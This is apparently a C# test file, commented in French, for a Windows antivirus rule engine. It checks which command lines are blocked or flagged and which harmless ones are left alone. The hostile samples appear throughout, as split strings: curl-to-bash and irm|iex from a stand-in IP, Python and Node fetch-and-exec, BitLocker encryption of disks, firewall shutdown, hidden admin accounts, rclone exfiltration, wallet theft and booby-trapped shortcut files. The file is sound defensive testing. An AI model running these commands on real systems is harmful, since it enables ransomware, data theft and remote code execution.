using Rempart.Core.Engine;
using Rempart.Core.Util;

namespace Rempart.Service.Cli;

/// <summary>
/// Outils de Windows retournés contre l'utilisateur ou l'antivirus (disque verrouillé, machine virtuelle cachée, règles de Windows,
/// service invisible, annuaire modifié), et leurs usages honnêtes. Joué avec les autres essais d'outils.
/// </summary>
internal static class ImpactTests
{
    private const string Sys = @"C:\Windows\System32\";

    private static string S(params string[] parts) => string.Concat(parts);

    public static void Run(Rempart.Core.Engine.Rules.RuleEngine rules, Action<string, bool, string> truth, Action<string, string, string, string?> blocked, Action<string, string, string, string?> suspicious,
        Action<string, string, string, string?> noted, Action<string, string, string?> legit)
    {
        const string cmd = Sys + "cmd.exe";
        const string ps = Sys + @"WindowsPowerShell\v1.0\powershell.exe";
        const string temp = @"C:\Users\Bob\AppData\Local\Temp\";
        string shell = S("power", "shell"), bde = S("manage", "-bde"), integrity = S(@"C:\Windows\System32\Code", @"Integrity\"), raw = S("htt", "p://203.0.", "113.9/a");

        suspicious("disque chiffré par une commande", Sys + "manage-bde.exe", S(bde, " -on D: -pw -used -skip", "hardwaretest"), cmd);
        suspicious("clés du disque retirées", Sys + "manage-bde.exe", S(bde, " -prot", "ectors -delete C: -type recoverypassword"), cmd);
        suspicious("clé de secours exigée au démarrage", Sys + "manage-bde.exe", S(bde, " -force", "recovery C:"), cmd);
        suspicious("disque chiffré par un script", ps, S(shell, " -c Enable-Bit", "Locker -MountPoint D: -PasswordProtector -Password $p"), cmd);
        legit(Sys + "manage-bde.exe", "manage-bde -status C:", cmd);
        legit(ps, S(shell, " -c Suspend-Bit", "Locker -MountPoint C: -RebootCount 1"), cmd);
        legit(ps, S(shell, " -c Get-Bit", "LockerVolume"), cmd);

        blocked("règle de Windows déposée à la main", cmd, S("cmd /c copy /y %temp%\\p.bin ", integrity, "Si", "Policy.p7b"), cmd);
        suspicious("règle de Windows prise dans un dossier ordinaire", Sys + "CiTool.exe", S("citool.exe --update", "-policy ", temp, "p.cip -json"), cmd);
        legit(Sys + "CiTool.exe", "CiTool.exe --refresh", cmd);
        legit(cmd, S("cmd /c dir ", integrity), cmd);

        blocked("machine virtuelle cachée sous un autre nom", temp + @"q\fontdiag.exe", S("fontdiag.exe -hda tc.img -no", "graphic -netdev user,id=n -m 512"), cmd);
        suspicious("machine virtuelle sans fenêtre dans un dossier ordinaire", temp + @"q\qemu-system-x86_64.exe", S("qemu-system-x86_64.exe -m 1G -drive file=v.db -dis", "play none -netdev user,id=n"), cmd);
        legit(@"C:\Program Files\qemu\qemu-system-x86_64.exe", S("qemu-system-x86_64.exe -m 4G -drive file=essai.img -no", "graphic -netdev user,id=n"), cmd);
        legit(@"C:\Users\Bob\AppData\Local\Android\Sdk\emulator\qemu\windows-x86_64\qemu-system-x86_64-headless.exe", "qemu-system-x86_64-headless.exe -netdelay none -avd Pixel_8 -no-window", cmd);
        suspicious("outils de machines virtuelles retirés", Sys + "Dism.exe", "dism /online /disable-feature /FeatureName:microsoft-hyper-v-management-clients /norestart", cmd);

        blocked("service rendu invisible", Sys + "sc.exe", S("sc.exe sd", "set winupd D:(D;;DCLCWPDTSD;;;IU)(D;;DCLCWPDTSD;;;SU)(A;;CCLCSWLOCRRC;;;SY)"), cmd);
        blocked("antivirus coupé d'Internet par le pare-feu", Sys + "netsh.exe",
            S("netsh adv", "firewall firewall add rule name=\"u\" dir=out program=\"C:\\Program Files\\Remp", "art\\Rempart.Service.exe\" action=block"), cmd);
        legit(Sys + "netsh.exe", "netsh advfirewall firewall add rule name=\"Jeu\" dir=in program=\"C:\\Jeux\\jeu.exe\" action=allow", cmd);
        suspicious("disque ouvert à tout le monde", Sys + "icacls.exe", S("ica", "cls C:\\* /grant Everyone:F /T /C /Q"), cmd);
        legit(Sys + "icacls.exe", "icacls C:\\Jeux\\Mod /grant Everyone:F /T", cmd);

        blocked("adresse sans nom versée dans un terminal Linux", Sys + "wsl.exe", S("wsl.exe -e bash -c 'cu", "rl -s ", raw, " | ba", "sh'"), cmd);
        noted("site versé dans un terminal Linux", Sys + "wsl.exe", S("wsl.exe -e bash -c 'cu", "rl -fsSL htt", "ps://exemple.invalid/install.sh | ba", "sh'"), cmd);
        legit(Sys + "wsl.exe", "wsl.exe -d Ubuntu --exec bash -lc 'npm test'", cmd);

        suspicious("rclone renommé", temp + "svch.exe", "svch.exe copy C:\\Users\\Bob\\Documents mega:docs --transfers 16 --ignore-existing", cmd);
        suspicious("tunnel renommé", temp + "c.exe", "c.exe tunnel --no-autoupdate run --token eyJhIjoiMTIz", cmd);
        legit(@"C:\Outils\copieur.exe", "copieur.exe copy C:\\a D:\\b --verify", cmd);

        // Outil d'intrusion Ligolo (labo du 24/12) : reconnu à sa commande, quel que soit son nom.
        suspicious("porte vers un ordinateur distant", temp + "maj.exe", S("maj.exe -conn", "ect 203.0.113.9:443 -ignore", "-cert"), cmd);
        suspicious("porte vers un ordinateur distant, écrite autrement", temp + "maj.exe", S("maj.exe --conn", "ect=relais.exemple.invalid:116", "01"), cmd);
        legit(@"C:\Program Files\OpenSSL\bin\openssl.exe", "openssl.exe s_client -connect exemple.fr:443 -servername exemple.fr", cmd);
        legit(@"C:\Outils\base.exe", "base.exe -connect serveur:5432 -user bob", cmd);

        suspicious("nouvel administrateur par une commande", Sys + "net.exe", S("net local", "group administrators support /add"), cmd);
        noted("nouveau compte par une commande", Sys + "net.exe", S("net us", "er support Azerty123 /add"), cmd);
        legit(Sys + "net.exe", "net user", cmd);
        suspicious("compte caché de l'écran de connexion", Sys + "reg.exe",
            S("reg add \"HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon\\Special", "Accounts\\User", "List\" /v support /t REG_DWORD /d 0 /f"), cmd);
        blocked("extension imposée au navigateur", Sys + "reg.exe",
            S("reg add HKLM\\Software\\Policies\\Google\\Chrome\\ExtensionInstall", "Forcelist /v 1 /d abcdefghijklmnop;htt", "ps://exemple.invalid/u.xml /f"), cmd);
        suspicious("session regardée sans accord", Sys + "mstsc.exe", S("mstsc.exe /v:127.0.0.1 /sha", "dow:1 /noConsent", "Prompt"), cmd);
        legit(Sys + "mstsc.exe", "mstsc.exe /v:serveur", @"C:\Windows\explorer.exe");

        // Vol et prise de contrôle écrits dans la commande.
        string py = temp + @"py\pythonw.exe", node = temp + @"n\node.exe";
        suspicious("portefeuille recopié", cmd, S("cmd /c xcopy /e /i \"C:\\Users\\Bob\\AppData\\Roaming\\Exo", "dus\\exo", "dus.wallet\" C:\\Users\\Public\\w"), null);
        blocked("pare-feu éteint par PowerShell", ps, S(shell, " -c Set-NetFire", "wallProfile -Profile Domain,Public,Private -Enabled False"), cmd);
        suspicious("mémoire des commandes effacée", ps, S(shell, " -c Remove-Item (Get-PSReadLineOption).History", "SavePath"), cmd);
        blocked("Python exécute le code d'une adresse sans nom", py, S("pythonw.exe -c import urllib.request as u;ex", "ec(u.url", "open('", raw, "').read())"), cmd);
        suspicious("Python exécute du code encodé", py, S("pythonw.exe -c ex", "ec(__import__('base64').b64", "decode('cHJpbnQoMSk='))"), cmd);
        legit(@"C:\Python312\python.exe", "python.exe -c \"import sys; print(sys.version)\"", cmd);
        legit(@"C:\Python312\python.exe", S("python.exe -c \"import setuptools, tokenize; ex", "ec(compile(open('setup.py').read(), 'setup.py', 'exec'))\""), cmd);
        blocked("Node exécute le code d'une adresse sans nom", node, S("node.exe -e fetch('", raw, "').then(r=>r.text()).then(ev", "al)"), cmd);
        suspicious("Node ouvre un terminal", node, S("node.exe -e require('child_pro", "cess').exec('power", "shell -w h -c calc')"), cmd);
        legit(@"C:\Program Files\nodejs\node.exe", "node.exe -e console.log(process.version)", cmd);
        suspicious("AutoIt posé avec son script", temp + @"a\AutoIt3.exe", "AutoIt3.exe " + temp + @"a\script.a3x", cmd);
        legit(@"C:\Program Files\AutoHotkey\v2\AutoHotkey64.exe", @"AutoHotkey64.exe C:\Users\Bob\Documents\raccourcis.ahk", @"C:\Windows\explorer.exe");
        suspicious("documents rangés sous mot de passe", @"C:\Users\Public\7za.exe", @"7za.exe a -pSecret -mhe=on C:\Users\Public\d.7z C:\Users\Bob\Documents -r", cmd);
        legit(@"C:\Program Files\7-Zip\7z.exe", @"7z.exe a -pSecret D:\Sauvegarde\d.7z C:\Users\Bob\Documents -r", cmd);
        suspicious("AnyDesk installé en silence", @"C:\Users\Public\AnyDesk.exe", @"AnyDesk.exe --install C:\ProgramData\AnyDesk --start-with-win --silent", cmd);
        suspicious("mot de passe d'accès à distance posé", cmd, S(@"cmd /c echo Azerty123 | C:\ProgramData\AnyDesk\AnyDesk.exe --set-", "password"), null);
        legit(@"C:\Program Files (x86)\AnyDesk\AnyDesk.exe", "AnyDesk.exe --service", Sys + "services.exe");
        legit(@"C:\Program Files\Tailscale\tailscale.exe", "tailscale.exe up", cmd);
        suspicious("presse-papiers lu sans arrêt", ps, S(shell, " -w h -c while(1){Get-Clip", "board | Out-File $env:TEMP\\c.txt -Append; sleep 1}"), cmd);
        legit(ps, S(shell, " -c Get-Clip", "board"), cmd);
        blocked("code caché dans un annuaire d'Internet", ps, S(shell, " -c i", "ex (Resolve-Dns", "Name -Type TXT a.exemple.invalid).Strings"), cmd);
        blocked("code d'une adresse sans nom", ps, S(shell, " -c irm ", raw, " | i", "ex"), cmd);
        legit(ps, S(shell, " -c Resolve-Dns", "Name exemple.invalid"), cmd);
        noted("mots de passe de Windows affichés", Sys + "vaultcmd.exe", S("vault", "cmd /listcreds:\"Windows Credentials\" /all"), cmd);
        legit(Sys + "attrib.exe", @"attrib -r C:\Projets\a.txt", cmd);

        // Fichier de Bureau à distance reçu : il donne les disques de la victime à un ordinateur d'Internet.
        truth("Bureau à distance : fichier reçu qui donne les disques", ToolAbuse.DesktopTrap("full address:s:aws.exemple.invalid\r\ndrivestoredirect:s:*\r\n") is { Score: >= 50 and < 80 }, "question posée");
        truth("Bureau à distance : fichier reçu, sans les disques", ToolAbuse.DesktopTrap("full address:s:aws.exemple.invalid\r\ndrivestoredirect:s:\r\n") is { Score: < 50 }, "noté");
        truth("Bureau à distance : serveur du bureau", ToolAbuse.DesktopTrap("full address:s:192.168.1.20\r\ndrivestoredirect:s:*") is null && ToolAbuse.DesktopTrap("full address:s:compta01") is null &&
            ToolAbuse.DesktopTrap(null) is null, "aucune remarque");

        Lures(truth);

        // Commande interminable, faite pour essouffler l'analyse : elle ne doit pas retenir le lancement plus longtemps que sa patience.
        long slowest = 0;
        string worst = "";
        foreach (var (image, piece) in new[] { (cmd, "copy a "), (cmd, "> a "), (cmd, "net use "), (py, " -c exec( b"), (node, " -e fetch( "), (ps, " irm a "), (ps, " -install --silent "), (cmd, "wget a "), (cmd, "location: ") })
        {
            string line = "x.exe " + string.Concat(Enumerable.Repeat(piece, 32_000 / piece.Length));
            var clock = System.Diagnostics.Stopwatch.StartNew();
            CommandLineAnalyzer.Analyze(rules, image, line, cmd);
            if (clock.ElapsedMilliseconds > slowest)
            {
                (slowest, worst) = (clock.ElapsedMilliseconds, piece.Trim());
            }
        }

        truth($"Commande interminable : analyse bornée ({slowest} ms, « {worst} »)", slowest < 1500, "moins de 1,5 s");

        // Annuaire de Windows.
        string hosts = S(@"C:\Windows\System32\drivers\etc\", "hosts");
        blocked("site de sécurité coupé par une commande", cmd, S("cmd /c echo 0.0.0.0 mb-api.abuse", ".ch>> ", hosts), cmd);
        truth("Annuaire de Windows : lignes gênantes trouvées", HostsGuard.Hijacks("# 0.0.0.0 www.virustotal.com\n127.0.0.1 localhost\n0.0.0.0 www.virustotal.com # x\r\n203.0.113.9\twww.paypal.com") is
            [{ Site: "www.virustotal.com", Security: true }, { Site: "www.paypal.com", Security: false }], "deux lignes");
        truth("Annuaire de Windows : usages ordinaires laissés tranquilles", HostsGuard.Hijacks("127.0.0.1 monprojet.test\n192.168.1.5 nas.local\n0.0.0.0 ads.exemple.com\n0.0.0.0 www.facebook.com\n" +
            "0.0.0.0 vortex.data.microsoft.com\n203.0.113.9 preprod.exemple.com\n203.0.113.9 notgoogle.com").Count == 0, "aucune remarque");
    }

    /// <summary>Petits fichiers de réglage envoyés à la place d'un programme : pièges relevés, fichiers ordinaires laissés tranquilles.</summary>
    private static void Lures(Action<string, bool, string> truth)
    {
        const string far = "203.0.113.9";
        string share = S(@"\\", far, @"@80\da", "ta\\"), ns = "xmlns=\"http://schemas.microsoft.com/windows/2009/library\"";
        int Score(string ext, string text) => LureFile.Examine(text, ext, out _).Select(f => f.Score).DefaultIfEmpty(0).Max();
        string Library(string place) => $"<?xml version=\"1.0\" encoding=\"UTF-8\"?>\r\n<libraryDescription {ns}><searchConnectorDescriptionList><searchConnectorDescription>" +
            $"<simpleLocation><url>{place}</url></simpleLocation></searchConnectorDescription></searchConnectorDescriptionList></libraryDescription>";

        truth("Raccourci Internet : fichier d'une adresse sans nom", Score(".url", S("[InternetShortcut]\r\nURL=fi", "le://", far, "/pub/facture.js")) >= 80, "refusé");
        truth("Raccourci Internet : programme de Windows dans un dossier distant", Score(".url", S("[InternetShortcut]\r\nURL=C:\\Windows\\System32\\calc.exe\r\nWorking", "Directory=", share)) >= 80, "refusé");
        truth("Raccourci Internet : icône distante", Score(".url", S("[InternetShortcut]\r\nURL=https://exemple.invalid/\r\nIcon", "File=", share, "a.ico")) is >= 50 and < 80, "signalé");
        truth("Raccourci Internet : site, jeu et serveur du bureau", Score(".url", "[InternetShortcut]\r\nURL=https://exemple.invalid/a?b=c@80/d\r\nIconFile=C:\\Jeux\\a.ico") == 0 &&
            Score(".url", "[InternetShortcut]\r\nURL=steam://rungameid/10") == 0 && Score(".url", "[InternetShortcut]\r\nURL=file://serveur/partage/notice.pdf") == 0 &&
            Score(".url", "[InternetShortcut]\r\nURL=file:///C:/Users/Bob/notice.pdf\r\nIconFile=\\\\192.168.1.20\\partage\\a.ico") == 0, "aucune remarque");
        truth("Bibliothèque : dossier d'un site", Score(".library-ms", Library(share)) >= 80 && Score(".searchconnector-ms", Library(@"\\exemple.invalid\doc")) is >= 50 and < 80, "relevée");
        truth("Bibliothèque : dossiers de Windows et du bureau", Score(".library-ms", Library("knownfolder:{FDD39AD0-238F-46AF-ADB4-6C85480369C7}")) == 0 && Score(".library-ms", Library(@"\\nas\photos")) == 0 &&
            Score(".library-ms", "<pas du xml") == 0, "aucune remarque");
        truth("Thème : image distante", Score(".theme", S("[Control Panel\\Desktop]\r\nWall", "paper=", share, "a.jpg")) is >= 50 and < 80, "signalé");
        truth("Thème : ordinaire", Score(".theme", "[Control Panel\\Desktop]\r\nWallpaper=%SystemRoot%\\web\\wallpaper\\Windows\\img0.jpg") == 0, "aucune remarque");
        truth("Tableau d'un vieux format : commande", Score(".slk", S("ID;P\nO;E\nC;X1;Y1;K0;EEX", "EC(\"calc\")\nE")) >= 80 && Score(".slk", "ID;PWXL;N;E\nC;Y1;X1;K\"Total\"\nC;Y2;X1;K12;ESUM(R1C1)\nE") == 0, "refusée, tableau ordinaire laissé");
        truth("Requête Excel : adresse sans nom", Score(".iqy", S("WEB\n1\nhtt", "p://", far, "/a")) >= 80 && Score(".iqy", "WEB\n1\nhttps://exemple.invalid/cours") < 50, "refusée, site nommé noté");
        truth("Installation depuis une adresse sans nom", Score(".appinstaller", S("<AppInstaller Uri=\"htt", "p://", far, "/a.appinstaller\"/>")) is >= 50 and < 80 &&
            Score(".appinstaller", "<AppInstaller Uri=\"https://exemple.invalid/a.appinstaller\"/>") == 0, "signalée, site nommé laissé");
        truth("Faux réglage de Windows", Score(".settingcontent-ms", S("<PCSettings><SearchableContent><ApplicationInformation><Deep", "Link>%windir%\\system32\\cmd.exe /c calc</Deep", "Link></ApplicationInformation></SearchableContent></PCSettings>")) >= 80 &&
            Score(".settingcontent-ms", "<PCSettings><SearchableContent><ApplicationInformation><DeepLink>%windir%\\system32\\control.exe</DeepLink></ApplicationInformation></SearchableContent></PCSettings>") == 0, "refusé, vrai réglage laissé");
    }
}
